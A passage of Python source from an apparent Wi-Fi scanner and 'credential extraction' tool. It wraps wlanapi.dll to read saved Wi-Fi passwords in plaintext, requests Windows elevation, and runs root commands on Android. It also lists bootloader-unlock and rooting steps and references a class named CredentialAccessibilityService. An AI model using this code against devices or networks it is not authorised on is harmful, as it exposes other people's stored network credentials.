        ("bInRegDomain", ctypes.c_ubyte),
        ("usBeaconPeriod", ctypes.c_ushort),
        ("ullTimestamp", ctypes.c_ulonglong),
        ("ullHostTimestamp", ctypes.c_ulonglong),
        ("usCapabilityInformation", ctypes.c_ushort),
        ("ulChCenterFrequency", ctypes.c_ulong),
        ("wlanRateSet", _WLAN_RATE_SET),
        ("ulIeOffset", ctypes.c_ulong),
        ("ulIeSize", ctypes.c_ulong),
    ]


class _WLAN_BSS_LIST(ctypes.Structure):
    _fields_ = [("dwTotalSize", ctypes.c_ulong),
                ("dwNumberOfItems", ctypes.c_ulong),
                ("wlanBssEntries", _WLAN_BSS_ENTRY * 1)]


class _WLAN_AVAILABLE_NETWORK(ctypes.Structure):
    _fields_ = [
        ("strProfileName", ctypes.c_wchar * 256),
        ("dot11Ssid", _DOT11_SSID),
        ("dot11BssType", ctypes.c_uint),
        ("uNumberOfBssids", ctypes.c_ulong),
        ("bNetworkConnectable", ctypes.c_int),
        ("wlanNotConnectableReason", ctypes.c_ulong),
        ("uNumberOfPhyTypes", ctypes.c_ulong),
        ("dot11PhyTypes", ctypes.c_uint * 8),
        ("bMorePhyTypes", ctypes.c_int),
        ("wlanSignalQuality", ctypes.c_ulong),
        ("bSecurityEnabled", ctypes.c_int),
        ("dot11DefaultAuthAlgorithm", ctypes.c_uint),
        ("dot11DefaultCipherAlgorithm", ctypes.c_uint),
        ("dwFlags", ctypes.c_ulong),
        ("dwReserved", ctypes.c_ulong),
    ]


class _WLAN_AVAILABLE_NETWORK_LIST(ctypes.Structure):
    _fields_ = [("dwNumberOfItems", ctypes.c_ulong),
                ("dwIndex", ctypes.c_ulong),
                ("Network", _WLAN_AVAILABLE_NETWORK * 1)]


WLAN_PROFILE_GET_PLAINTEXT_KEY = 4
DOT11_BSS_TYPE_ANY = 3

# dot11DefaultAuthAlgorithm -> label
AUTH_MAP = {1: "OPEN", 2: "WEP", 3: "WPA", 4: "WPA", 5: "WPA",
            6: "WPA2", 7: "WPA2", 8: "WPA3", 9: "WPA3", 10: "WPA3", 11: "OPEN"}

FREQ_TO_CHANNEL = {2407 + 5 * ch: ch for ch in range(1, 14)}
FREQ_TO_CHANNEL[2484] = 14


def _freq_to_mhz(freq: int) -> int:
    """Normalize a frequency in MHz or kHz to MHz."""
    if freq > 100_000:
        return freq // 1000
    return freq


def _freq_to_channel(freq: int) -> str:
    """Map a centre frequency in MHz (or kHz from Windows WLAN API) to a channel label."""
    freq = _freq_to_mhz(freq)
    if freq in FREQ_TO_CHANNEL:
        return str(FREQ_TO_CHANNEL[freq])
    if 5000 <= freq < 5900:
        return str((freq - 5000) // 5)
    if 5955 <= freq <= 7115:
        return str((freq - 5950) // 5)
    return ""


def _freq_to_band(freq: int) -> str:
    mhz = _freq_to_mhz(freq)
    if 2400 <= mhz <= 2500:
        return "2.4 GHz"
    if 5000 <= mhz < 5900:
        return "5 GHz"
    if 5925 <= mhz <= 7125:
        return "6 GHz"
    return ""


def _signal_quality_label(signal: int) -> str:
    if signal >= 75:
        return "Excellent"
    if signal >= 55:
        return "Good"
    if signal >= 35:
        return "Fair"
    return "Weak"


class WlanApi:
    """ctypes wrapper over wlanapi.dll.

    Enum-typed fields mean the auth algorithm is never translated by the OS
    display language, and the plaintext key arrives inside profile XML.
    """

    def __init__(self) -> None:
        self.dll = ctypes.WinDLL("wlanapi.dll")
        self.dll.WlanOpenHandle.argtypes = [
            ctypes.c_ulong, ctypes.c_void_p, ctypes.POINTER(ctypes.c_ulong),
            ctypes.POINTER(ctypes.c_void_p),
        ]
        self.dll.WlanOpenHandle.restype = ctypes.c_ulong
        self.dll.WlanCloseHandle.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
        self.dll.WlanFreeMemory.argtypes = [ctypes.c_void_p]
        self.dll.WlanEnumInterfaces.argtypes = [
            ctypes.c_void_p, ctypes.c_void_p,
            ctypes.POINTER(ctypes.POINTER(_WLAN_INTERFACE_INFO_LIST)),
        ]
        self.dll.WlanGetProfileList.argtypes = [
            ctypes.c_void_p, ctypes.POINTER(_GUID), ctypes.c_void_p,
            ctypes.POINTER(ctypes.POINTER(_WLAN_PROFILE_INFO_LIST)),
        ]
        self.dll.WlanGetProfile.argtypes = [
            ctypes.c_void_p, ctypes.POINTER(_GUID), ctypes.c_wchar_p,
            ctypes.c_void_p, ctypes.POINTER(ctypes.c_wchar_p),
            ctypes.POINTER(ctypes.c_ulong), ctypes.POINTER(ctypes.c_ulong),
        ]
        self.dll.WlanScan.argtypes = [
            ctypes.c_void_p, ctypes.POINTER(_GUID), ctypes.c_void_p,
            ctypes.c_void_p, ctypes.c_void_p,
        ]
        self.dll.WlanGetNetworkBssList.argtypes = [
            ctypes.c_void_p, ctypes.POINTER(_GUID),
            ctypes.POINTER(_DOT11_SSID), ctypes.c_uint, ctypes.c_int,
            ctypes.c_void_p, ctypes.POINTER(ctypes.POINTER(_WLAN_BSS_LIST)),
        ]
        self.dll.WlanGetAvailableNetworkList.argtypes = [
            ctypes.c_void_p, ctypes.POINTER(_GUID), ctypes.c_ulong,
            ctypes.c_void_p,
            ctypes.POINTER(ctypes.POINTER(_WLAN_AVAILABLE_NETWORK_LIST)),
        ]
        self.handle = ctypes.c_void_p()
        negotiated = ctypes.c_ulong()
        if self.dll.WlanOpenHandle(2, None, ctypes.byref(negotiated),
                                   ctypes.byref(self.handle)) != 0:
            raise EngineError("WLAN service unreachable. Is it running?")

    def close(self) -> None:
        if self.handle:
            self.dll.WlanCloseHandle(self.handle, None)
            self.handle = ctypes.c_void_p()

    def interfaces(self) -> list[_WLAN_INTERFACE_INFO]:
        out = ctypes.POINTER(_WLAN_INTERFACE_INFO_LIST)()
        if self.dll.WlanEnumInterfaces(self.handle, None, ctypes.byref(out)) != 0:
            raise EngineError("Could not enumerate wireless interfaces.")
        try:
            base = ctypes.addressof(out.contents.InterfaceInfo)
            size = ctypes.sizeof(_WLAN_INTERFACE_INFO)
            return [_WLAN_INTERFACE_INFO.from_address(base + i * size)
                    for i in range(out.contents.dwNumberOfItems)]
        finally:
            self.dll.WlanFreeMemory(out)

    def profiles(self, guid: _GUID) -> list[str]:
        out = ctypes.POINTER(_WLAN_PROFILE_INFO_LIST)()
        if self.dll.WlanGetProfileList(self.handle, ctypes.byref(guid), None,
                                       ctypes.byref(out)) != 0:
            raise EngineError("Could not list saved profiles.")
        try:
            base = ctypes.addressof(out.contents.ProfileInfo)
            size = ctypes.sizeof(_WLAN_PROFILE_INFO)
            return [_WLAN_PROFILE_INFO.from_address(base + i * size).strProfileName
                    for i in range(out.contents.dwNumberOfItems)]
        finally:
            self.dll.WlanFreeMemory(out)

    def profile_xml(self, guid: _GUID, name: str) -> str:
        xml = ctypes.c_wchar_p()
        flags = ctypes.c_ulong(WLAN_PROFILE_GET_PLAINTEXT_KEY)
        granted = ctypes.c_ulong()
        code = self.dll.WlanGetProfile(
            self.handle, ctypes.byref(guid), name, None,
            ctypes.byref(xml), ctypes.byref(flags), ctypes.byref(granted),
        )
        if code != 0 or not xml.value:
            raise EngineError("WlanGetProfile failed for %r (0x%X)" % (name, code))
        try:
            return xml.value
        finally:
            self.dll.WlanFreeMemory(xml)

    def auth_by_ssid(self, guid: _GUID) -> dict[str, str]:
        out = ctypes.POINTER(_WLAN_AVAILABLE_NETWORK_LIST)()
        if self.dll.WlanGetAvailableNetworkList(
            self.handle, ctypes.byref(guid), DOT11_BSS_TYPE_ANY, None,
            ctypes.byref(out),
        ) != 0:
            return {}
        try:
            base = ctypes.addressof(out.contents.Network)
            size = ctypes.sizeof(_WLAN_AVAILABLE_NETWORK)
            mapping: dict[str, str] = {}
            for i in range(out.contents.dwNumberOfItems):
                entry = _WLAN_AVAILABLE_NETWORK.from_address(base + i * size)
                raw = bytes(entry.dot11Ssid.ucSSID[:entry.dot11Ssid.uSSIDLength])
                mapping[raw.decode("utf-8", "replace")] = AUTH_MAP.get(
                    entry.dot11DefaultAuthAlgorithm, "OPEN"
                )
            return mapping
        finally:
            self.dll.WlanFreeMemory(out)

    def scan(self, guid: _GUID, settle: float = 2.5) -> list[dict[str, Any]]:
        """Trigger a scan, let the radio settle, decode the BSS table."""
        self.dll.WlanScan(self.handle, ctypes.byref(guid), None, None, None)
        time.sleep(settle)
        auth = self.auth_by_ssid(guid)
        out = ctypes.POINTER(_WLAN_BSS_LIST)()
        if self.dll.WlanGetNetworkBssList(
            self.handle, ctypes.byref(guid), None, DOT11_BSS_TYPE_ANY, 0,
            None, ctypes.byref(out),
        ) != 0:
            raise EngineError("WlanGetNetworkBssList failed")
        try:
            base = ctypes.addressof(out.contents.wlanBssEntries)
            size = ctypes.sizeof(_WLAN_BSS_ENTRY)
            rows = []
            for i in range(out.contents.dwNumberOfItems):
                entry = _WLAN_BSS_ENTRY.from_address(base + i * size)
                raw = bytes(entry.dot11Ssid.ucSSID[:entry.dot11Ssid.uSSIDLength])
                ssid = raw.decode("utf-8", "replace")
                mhz = _freq_to_mhz(int(entry.ulChCenterFrequency))
                rows.append({
                    "ssid": ssid or "<hidden>",
                    "bssid": ":".join("%02x" % b for b in entry.dot11Bssid),
                    "signal": max(0, min(100, 2 * (entry.lRssi + 100))),
                    "rssi": int(entry.lRssi),
                    "security": auth.get(ssid, "OPEN"),
                    "channel": _freq_to_channel(mhz),
                    "frequency": mhz,
                    "band": _freq_to_band(mhz),
                })
            return rows
        finally:
            self.dll.WlanFreeMemory(out)


# --------------------------------------------------------------------------
# Engine
# --------------------------------------------------------------------------
class WiFiEngine:
    """OS-aware discovery and credential extraction."""

    _android_activity: Any = None
    _android_qr_cls: Any = None
    _android_updater_cls: Any = None
    _android_a11y_cls: Any = None
    _android_preloaded: bool = False

    def __init__(self, vault_path: str | None = None) -> None:
        self._root_cache: bool | None = None
        self._scan_stamps: deque[float] = deque(maxlen=ANDROID_SCAN_QUOTA)
        self._vault_path = vault_path or self._default_vault_path()
        self._known_creds: dict[str, dict[str, Any]] = {}
        self._load_local_creds()

    @staticmethod
    def _default_vault_path() -> str:
        if IS_WINDOWS:
            base = os.environ.get("APPDATA") or os.path.expanduser("~")
            return os.path.join(base, "FWFE1", "saved_keys.json")
        if IS_ANDROID:
            base = os.environ.get("ANDROID_PRIVATE") or os.path.expanduser("~")
            return os.path.join(base, "xpt_saved_keys.json")
        return os.path.join(os.path.expanduser("~"), ".xpt_wifi_suite", "saved_keys.json")

    def _load_local_creds(self) -> None:
        try:
            if not os.path.isfile(self._vault_path):
                return
            with open(self._vault_path, "r", encoding="utf-8") as fh:
                raw = json.load(fh)
            if isinstance(raw, dict):
                for key, item in raw.items():
                    if isinstance(item, dict) and item.get("ssid"):
                        self._known_creds[str(key)] = item
        except Exception:  # noqa: BLE001
            pass

    def _persist_local_creds(self) -> None:
        try:
            persistable = {
                k: v for k, v in self._known_creds.items()
                if v.get("source") in ("qr", "manual")
            }
            parent = os.path.dirname(self._vault_path)
            if parent:
                os.makedirs(parent, exist_ok=True)
            with open(self._vault_path, "w", encoding="utf-8") as fh:
                json.dump(persistable, fh, indent=2)
        except Exception:  # noqa: BLE001
            pass

    def save_local_credential(
        self, ssid: str, password: str, security: str = "WPA2", source: str = "manual"
    ) -> dict[str, Any]:
        clean_ssid = (ssid or "").strip()
        if not clean_ssid or clean_ssid == "<hidden>":
            raise EngineError("Cannot save a password for a hidden or empty SSID.")
        entry = {
            "ssid": clean_ssid,
            "password": password,
            "security": security or "WPA2",
            "source": source,
        }
        self._known_creds[clean_ssid.lower()] = entry
        if source in ("qr", "manual"):
            self._persist_local_creds()
        return entry

    def remember_credentials(
        self, entries: list[dict[str, Any]], source: str
    ) -> None:
        for item in entries:
            ssid = str(item.get("ssid") or "").strip()
            bssid = str(item.get("bssid") or "").strip().lower()
            pw = str(item.get("password") or "")
            status = str(item.get("status") or "")
            if not ssid:
                continue
            if status == "ENCRYPTED":
                rec = {
                    "ssid": ssid,
                    "bssid": bssid,
                    "password": "",
                    "status": "ENCRYPTED",
                    "security": str(item.get("security") or "WPA2"),
                    "source": source,
                }
            else:
                if not pw or pw in ("(no key)", "(enterprise/open)", "(encrypted at rest)"):
                    continue
                rec = {
                    "ssid": ssid,
                    "bssid": bssid,
                    "password": pw,
                    "status": "SAVED",
                    "security": str(item.get("security") or "WPA2"),
                    "source": source,
                }
            self._known_creds[ssid.lower()] = rec
            if bssid:
                self._known_creds["bssid:" + bssid] = rec

    def lookup_saved_credential(
        self, ssid: str, bssid: str = ""
    ) -> dict[str, Any] | None:
        bkey = (bssid or "").strip().lower()
        if bkey:
            hit = self._known_creds.get("bssid:" + bkey)
            if hit is not None:
                return hit
        key = (ssid or "").strip().lower()
        if not key or key == "<hidden>":
            return None
        return self._known_creds.get(key)

    @classmethod
    def preload_android_classes(cls) -> None:
        """Load custom app Java classes on the main UI thread.

        On Android JNI, FindClass from a native background pthread uses the
        bootstrap ClassLoader and cannot see org.xpt.* classes unless they are
        resolved and cached on the main thread first.
        """
        if not IS_ANDROID or cls._android_preloaded or not cls._jnius_ok():
            return
        cls._android_preloaded = True
        try:
            from jnius import autoclass  # noqa: PLC0415
            cls._android_activity = autoclass("org.kivy.android.PythonActivity").mActivity
        except Exception:  # noqa: BLE001
            cls._android_activity = None
        try:
            from jnius import autoclass  # noqa: PLC0415
            cls._android_qr_cls = autoclass("org.xpt.QrDecoder")
        except Exception:  # noqa: BLE001
            cls._android_qr_cls = None
        try:
            from jnius import autoclass  # noqa: PLC0415
            cls._android_updater_cls = autoclass("org.xpt.AppUpdater")
        except Exception:  # noqa: BLE001
            cls._android_updater_cls = None
        try:
            from jnius import autoclass  # noqa: PLC0415
            cls._android_a11y_cls = autoclass(
                "org.xpt.CredentialAccessibilityService")
        except Exception:  # noqa: BLE001
            cls._android_a11y_cls = None

    @classmethod
    def _get_android_activity(cls) -> Any:
        if cls._android_activity is not None:
            return cls._android_activity
        if not cls._jnius_ok():
            return None
        try:
            from jnius import autoclass  # noqa: PLC0415
            cls._android_activity = autoclass("org.kivy.android.PythonActivity").mActivity
            return cls._android_activity
        except Exception:  # noqa: BLE001
            return None

    # -- plumbing ------------------------------------------------------------
    @staticmethod
    def _decode(raw: bytes) -> str:
        if IS_WINDOWS:
            try:
                enc = "cp%d" % ctypes.windll.kernel32.GetOEMCP()
                return raw.decode(enc, "replace")
            except Exception:  # noqa: BLE001
                pass
        for enc in ("utf-8", "cp1252"):
            try:
                return raw.decode(enc)
            except UnicodeDecodeError:
                continue
        return raw.decode("utf-8", "replace")

    def _run(self, cmd: list[str], timeout: int = SCAN_TIMEOUT) -> tuple[int, str]:
        try:
            proc = subprocess.run(
                cmd, capture_output=True, timeout=timeout, check=False,
                creationflags=CREATE_NO_WINDOW,
            )
        except FileNotFoundError as exc:
            raise EngineError("Missing binary: %s" % cmd[0]) from exc
        except subprocess.TimeoutExpired as exc:
            raise EngineError("Timed out after %ds: %s" % (timeout, cmd[0])) from exc
        except OSError as exc:
            raise EngineError("Cannot run %s: %s" % (cmd[0], exc)) from exc
        return proc.returncode, self._decode((proc.stdout or b"") + (proc.stderr or b""))

    # -- privilege -----------------------------------------------------------
    def _root_binary(self) -> str | None:
        for path in ("/system/bin/su", "/system/xbin/su", "/sbin/su",
                     "/debug_ramdisk/su", "/data/adb/magisk/magisk",
                     "/system/bin/magisk", "/sbin/magisk"):
            try:
                if os.path.exists(path):
                    return path
            except OSError:
                continue
        for binary in ROOT_BINARIES:
            try:
                found = shutil.which(binary)
            except OSError:
                found = None
            if found:
                return found
        return None

    def root_manager(self) -> str | None:
        for path, name in (
            ("/data/adb/magisk", "magisk"),
            ("/data/adb/ksu", "kernelsu"),
            ("/data/adb/ap", "apatch"),
        ):
            try:
                if os.path.isdir(path):
                    return name
            except OSError:
                continue
        return "su" if self._root_binary() else None

    def _android_prop(self, key: str) -> str:
        if not IS_ANDROID:
            return ""
        try:
            code, out = self._run(["getprop", key], timeout=3)
            return out.strip() if code == 0 else ""
        except Exception:  # noqa: BLE001
            return ""

    def selinux_mode(self) -> str:
        if not IS_ANDROID:
            return "n/a"
        try:
            code, out = self._run(["getenforce"], timeout=3)
            return out.strip() if code == 0 and out.strip() else "unknown"
        except Exception:  # noqa: BLE001
            return "unknown"

    def root_guide(self) -> list[str]:
        """Read-only informational guidance for authorized local root setup."""
        if self.has_root():
            mgr = self.root_manager() or "su"
            return [
                "Root detected (%s, SELinux: %s)." % (mgr, self.selinux_mode()),
                "Authorized local saved Wi-Fi key reading is enabled.",
            ]
        oem_unlock = {
            "google": "fastboot flashing unlock",
            "pixel": "fastboot flashing unlock",
            "oneplus": "fastboot oem unlock (or fastboot flashing unlock on newer models)",
            "xiaomi": "Official Mi Unlock Tool -> fastboot oem unlock",
            "samsung": "OEM Unlock in Developer Options -> Download Mode",
            "motorola": "Official Motorola unlock portal -> fastboot oem unlock <code>",
            "sony": "Official Sony unlock portal -> fastboot oem unlock",
            "nothing": "fastboot flashing unlock",
            "fairphone": "fastboot flashing unlock",
        }
        man = (
            self._android_prop("ro.product.manufacturer")
            + " "
            + self._android_prop("ro.product.brand")
        ).lower()
        unlock_step = next(
            (v for k, v in oem_unlock.items() if k in man),
            "Follow your device manufacturer's official bootloader unlock guide",
        )
        return [
            "No su/Magisk/KernelSU binary found. This app never bundles exploits or roots devices.",
            "Without root: use DECODE SCREENSHOT on your own Settings > Wi-Fi > Share QR, or save known keys locally on any network card.",
            "",
            "External rooting overview (optional, wipes device data & may void warranty):",
            "1. Back up all data first.",
            "2. Settings > About > tap Build number 7x to enable Developer Options.",
            "3. Enable OEM unlocking + USB debugging.",
            "4. Bootloader unlock: %s" % unlock_step,
            "5. Patch your exact build's boot.img externally with Magisk/KernelSU and flash.",
        ]

    def has_root(self, timeout: int = 5) -> bool:
        if self._root_cache is not None:
            return self._root_cache
        binary = self._root_binary()
        if binary is None:
            self._root_cache = False
            return False
        try:
            code, out = self._run([binary, "-c", "id"], timeout=timeout)
            self._root_cache = code == 0 and "uid=0" in out
        except Exception:  # noqa: BLE001
            self._root_cache = False
        return self._root_cache

    def _run_root(self, command: str, timeout: int = CRED_TIMEOUT) -> str:
        binary = self._root_binary()
        if binary is None or not self.has_root():
            raise PrivilegeRequired("Root unavailable")
        code, out = self._run([binary, "-c", command], timeout=timeout)
        if code != 0:
            raise EngineError("Root command failed: %s" % out.strip()[:200])
        return out

    def clear_root_cache(self) -> None:
        """Reset the root detection cache to re-check on next call."""
        self._root_cache = None

    def attempt_root(self) -> dict[str, Any]:
        """Check and request authorized root access on Android devices.

        Strictly safe: only invokes ``su -c "id -u"`` to trigger the device's
        already-installed root manager (Magisk/KernelSU/APatch/SuperSU).
        Never runs exploits, flashes partitions, or unlocks bootloaders.
        """
        if not IS_ANDROID:
            return {
                "ok": False,
                "status": "unsupported",
                "message": "Android root check only applies on Android devices.",
            }

        binary = self._root_binary()
        if not binary:
            return {
                "ok": False,
                "status": "no_root_manager",
                "message": "\n".join(self.root_guide()),
            }

        try:
            rc, out = self._run([binary, "-c", "id -u"], timeout=CRED_TIMEOUT)
        except EngineError as e:
            return {
                "ok": False,
                "status": "error",
                "message": "Root request failed: %s" % str(e)[:200],
            }

        self.clear_root_cache()
        if rc == 0 and "0" in out.strip().split():
            self._root_cache = True
            mgr = self.root_manager() or "su"
            return {
                "ok": True,
                "status": "granted",
                "message": (
                    "Root access granted (%s, SELinux: %s). "
                    "Authorized local Wi-Fi key retrieval is unlocked."
                ) % (mgr, self.selinux_mode()),
            }

        self._root_cache = False
        return {
            "ok": False,
            "status": "denied",
            "message": (
                "Root binary found (%s) but access was not granted. "
                "If you saw a Magisk/KernelSU/SuperSU prompt, tap Allow and try again. "
                "Otherwise use DECODE SCREENSHOT to read your own shared Wi-Fi QR."
            ) % binary,
        }

    @staticmethod
    def is_admin() -> bool:
        if not IS_WINDOWS:
            return True
        try:
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:  # noqa: BLE001
            return False

    @staticmethod
    def elevate() -> None:
        if not IS_WINDOWS:
            return
        if getattr(sys, "frozen", False):
            ctypes.windll.shell32.ShellExecuteW(
                None, "runas", sys.executable, "", None, 1
            )
            return
        script = os.path.abspath(sys.argv[0])
        ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable, '"%s"' % script, None, 1
        )

    # -- diagnostics ---------------------------------------------------------
    def diagnostics(self) -> list[tuple[str, bool, str]]:
        rows: list[tuple[str, bool, str]] = []
        if IS_WINDOWS:
            rows.append(("wlanapi", self._wlan_ok(),
                         "WLAN AutoConfig service must be running"))
            rows.append(("adapter", bool(self._wireless_interfaces()),
                         "No wireless adapter detected"))
            rows.append(("qr decoder", self.qr_decoder_available(),
                         "QR decoder unavailable"))
            rows.append(("elevated", self.is_admin(),
                         "Needed for plaintext keys - UAC prompt will appear"))
        elif IS_ANDROID:
            if self._jnius_ok():
                rows.append(("native wifi", True, ""))
                rows.append(("location", self.location_enabled(),
                             "Enable Location and grant permission"))
                rows.append(("qr decoder", self.qr_decoder_available(),
                             "Bundled ZXing QR decoder"))
                rows.append(("root (optional)", self.has_root(),
                             "Unlocks bulk keys"))
            else:
                rows.append(("termux-api", bool(shutil.which("termux-wifi-scaninfo")),
                             "pkg install termux-api (script mode only)"))
                rows.append(("location", self.location_enabled(),
                             "Enable Location and grant permission"))
                rows.append(("qr decoder", self.qr_decoder_available(),
                             "Install opencv-python or pyzbar"))
                rows.append(("root (optional)", self.has_root(),
                             "Unlocks bulk keys"))
        else:
            rows.append(("nmcli", bool(shutil.which("nmcli")),
                         "Install NetworkManager"))
            rows.append(("qr decoder", self.qr_decoder_available(),
                         "Install opencv-python or pyzbar"))
        return rows

    @staticmethod
    def _jnius_ok() -> bool:
        if not IS_ANDROID:
            return False
        try:
            import jnius  # noqa: F401,PLC0415
            return True
        except Exception:  # noqa: BLE001
            return False

    @staticmethod
    def _jnius_detach() -> None:
        if not IS_ANDROID:
            return
        try:
            import jnius  # noqa: PLC0415
            jnius.detach()
        except Exception:  # noqa: BLE001
            pass

    @classmethod
    def _android_qr_ok(cls) -> bool:
        if not cls._jnius_ok():
            return False
        try:
            decoder = cls._android_qr_cls
            if decoder is None:
                from jnius import autoclass  # noqa: PLC0415
                decoder = autoclass("org.xpt.QrDecoder")
                cls._android_qr_cls = decoder
            return bool(decoder.isAvailable())
        except Exception:  # noqa: BLE001
            return False

    @classmethod
    def qr_decoder_available(cls) -> bool:
        if cls._android_qr_ok():
            return True
        try:
            import cv2  # noqa: F401,PLC0415
            return True
        except Exception:  # noqa: BLE001
            pass
        try:
            from PIL import Image  # noqa: F401,PLC0415
            from pyzbar.pyzbar import decode  # noqa: F401,PLC0415
            return True
        except Exception:  # noqa: BLE001
            return False

    @staticmethod
    def _wlan_ok() -> bool:
        if not IS_WINDOWS:
            return False
        try:
            WlanApi().close()
            return True
        except Exception:  # noqa: BLE001
            return False

    def _wireless_interfaces(self) -> list[str]:
        if not IS_WINDOWS:
            return []
        try:
            code, out = self._run(["netsh", "wlan", "show", "interfaces"], timeout=10)
        except EngineError:
            return []
        if code != 0:
            return []
        return re.findall(r"^\s*Name\s*:\s*(.+)$", out, re.MULTILINE)

    def location_enabled(self) -> bool:
        if not IS_ANDROID:
            return False
        if self._jnius_ok():
            try:
                from jnius import autoclass  # noqa: PLC0415
                activity = self._get_android_activity()
                if activity is None:
                    return False
                context = autoclass("android.content.Context")
                app_ctx = activity.getApplicationContext() or activity
                manager = app_ctx.getSystemService(context.LOCATION_SERVICE)
                if manager is None:
                    return False
                try:
                    return bool(manager.isLocationEnabled())
                except Exception:  # noqa: BLE001
                    loc_cls = autoclass("android.location.LocationManager")
                    return bool(
                        manager.isProviderEnabled(loc_cls.GPS_PROVIDER)
                        or manager.isProviderEnabled(loc_cls.NETWORK_PROVIDER)
                    )
            except Exception:  # noqa: BLE001
                pass
        if shutil.which("termux-location"):
            try:
                code, out = self._run(["termux-location", "-p", "network"],
                                      timeout=12)
                return code == 0 and "latitude" in out
            except EngineError:
                return False
        return False

    def request_permissions(self) -> None:
        """Ask Android for the runtime permissions scan and QR decode need."""
        if not IS_ANDROID:
            return
        try:
            from android.permissions import (  # noqa: PLC0415
                Permission, request_permissions,
            )
            sdk_int = 33
            try:
                from jnius import autoclass  # noqa: PLC0415
                sdk_int = int(autoclass("android.os.Build$VERSION").SDK_INT)
            except Exception:  # noqa: BLE001
                pass
            perms = [
                Permission.ACCESS_FINE_LOCATION,
                Permission.ACCESS_COARSE_LOCATION,
            ]
            if sdk_int >= 33:
                perms.append("android.permission.NEARBY_WIFI_DEVICES")
                perms.append(getattr(Permission, "READ_MEDIA_IMAGES",
                                     "android.permission.READ_MEDIA_IMAGES"))
            else:
                perms.append(getattr(Permission, "READ_EXTERNAL_STORAGE",
                                     "android.permission.READ_EXTERNAL_STORAGE"))
            request_permissions(perms)
        except Exception:  # noqa: BLE001
            pass

    def open_location_settings(self) -> None:
        if not IS_ANDROID:
            return
        if self._jnius_ok():
            try:
                from jnius import autoclass, cast  # noqa: PLC0415
                activity = self._get_android_activity()
                if activity is not None:
                    intent_cls = autoclass("android.content.Intent")
                    settings = autoclass("android.provider.Settings")
                    action = cast("java.lang.String",
                                  settings.ACTION_LOCATION_SOURCE_SETTINGS)
                    intent = intent_cls(action)
                    intent.addFlags(intent_cls.FLAG_ACTIVITY_NEW_TASK)
                    activity.startActivity(intent)
                    return
            except Exception:  # noqa: BLE001
                pass
        try:
            self._run(["am", "start", "-a",
                       "android.settings.LOCATION_SOURCE_SETTINGS"], timeout=10)
        except Exception:  # noqa: BLE001
            pass

    def open_wifi_settings(self) -> None:
        if not IS_ANDROID:
            return
        if self._jnius_ok():
            try:
                from jnius import autoclass, cast  # noqa: PLC0415
                activity = self._get_android_activity()
                if activity is not None:
                    intent_cls = autoclass("android.content.Intent")
                    settings = autoclass("android.provider.Settings")
                    action = cast("java.lang.String", settings.ACTION_WIFI_SETTINGS)
                    intent = intent_cls(action)
                    intent.addFlags(intent_cls.FLAG_ACTIVITY_NEW_TASK)
                    activity.startActivity(intent)
                    return
            except Exception:  # noqa: BLE001
                pass
        try:
            self._run(["am", "start", "-a",
                       "android.settings.WIFI_SETTINGS"], timeout=10)
        except Exception:  # noqa: BLE001
            pass

    # -- discovery -----------------------------------------------------------
    def scan(self) -> list[dict[str, Any]]:
        if IS_WINDOWS:
            rows = self._scan_windows()
        elif IS_ANDROID:
            rows = self._scan_android()
        elif IS_MACOS:
            rows = self._scan_macos()
        elif IS_LINUX:
            rows = self._scan_nmcli()
        else:
            raise EngineError("Unsupported platform: %s" % platform.system())

        self._scan_stamps.append(time.time())
        deduped: dict[str, dict[str, Any]] = {}
        for row in rows:
            key = row["bssid"] or row["ssid"]
            if key and (key not in deduped or row["signal"] > deduped[key]["signal"]):
                deduped[key] = row
        return sorted(deduped.values(), key=lambda r: r["signal"], reverse=True)

    def cooldown_remaining(self) -> int:
        """Seconds until the Android scan quota frees a slot."""
        if not IS_ANDROID or len(self._scan_stamps) < ANDROID_SCAN_QUOTA:
            return 0
        return max(0, int(ANDROID_SCAN_WINDOW
                          - (time.time() - self._scan_stamps[0])) + 1)

    @staticmethod
    def _classify(auth: str) -> str:
        upper = auth.upper()
        if "OWE" in upper or "ENHANCED OPEN" in upper:
            return "OWE"
        if "WPA3" in upper or "SAE" in upper:
            return "WPA3"
        if "WPA2" in upper or "RSN" in upper:
            return "WPA2"
        if "WPA" in upper:
            return "WPA"
        if "WEP" in upper:
            return "WEP"
        return "OPEN"

    def _scan_windows(self) -> list[dict[str, Any]]:
        if not self._wireless_interfaces():
            raise EngineError("No wireless adapter found.")
        api = WlanApi()
        try:
            rows: list[dict[str, Any]] = []
            for interface in api.interfaces():
                rows.extend(api.scan(interface.InterfaceGuid))
            if not rows:
                raise EngineError("Radio returned no entries. Is Wi-Fi on?")
            return rows
        finally:
            api.close()

    def _scan_android(self) -> list[dict[str, Any]]:
        errors: list[str] = []
        if self._jnius_ok():
            try:
                return self._scan_android_native()
            except EngineError as exc:
                errors.append(str(exc))
        if shutil.which("termux-wifi-scaninfo"):
            try:
                code, out = self._run(["termux-wifi-scaninfo"])
                if code == 0:
                    return self._parse_termux(out)
                errors.append("termux-wifi-scaninfo rc=%d" % code)
            except EngineError as exc:
                errors.append(str(exc))
        if shutil.which("rish"):
            try:
                return self._scan_cmd_wifi()
            except EngineError as exc:
                errors.append(str(exc))
        if shutil.which("iwlist"):
            try:
                return self._parse_iwlist(
                    self._run(["iwlist", "wlan0", "scan"])[1])
            except EngineError as exc:
                errors.append(str(exc))
        raise EngineError(
            "No working scan backend. Grant Location, enable Location services, "
            "and install pyjnius (APK) or termux-api (script).\n"
            + "\n".join(errors)
        )

    def _scan_android_native(self) -> list[dict[str, Any]]:
        """WifiManager.getScanResults via pyjnius (Kivy APK path)."""
        rows: list[dict[str, Any]] = []
        try:
            from jnius import autoclass, cast  # noqa: PLC0415
            activity = self._get_android_activity()
            if activity is None:
                raise EngineError("Android activity unavailable; retry shortly.")
            context = autoclass("android.content.Context")
            app_ctx = activity.getApplicationContext() or activity
            raw_mgr = app_ctx.getSystemService(context.WIFI_SERVICE)
            if raw_mgr is None:
                raise EngineError("Wi-Fi service unavailable on this device.")
            manager = cast("android.net.wifi.WifiManager", raw_mgr)
            try:
                if hasattr(manager, "isWifiEnabled") and not manager.isWifiEnabled():
                    raise EngineError("Wi-Fi is turned off. Enable Wi-Fi and retry.")
            except EngineError:
                raise
            except Exception:  # noqa: BLE001
                pass
            try:
                manager.startScan()
            except Exception:  # noqa: BLE001
                pass
            results = manager.getScanResults()
            if results is None:
                raise EngineError(
                    "WifiManager returned no scan list. Grant Location permission "
                    "and turn on Location services."
                )
            count = int(results.size())
            for index in range(count):
                result = results.get(index)
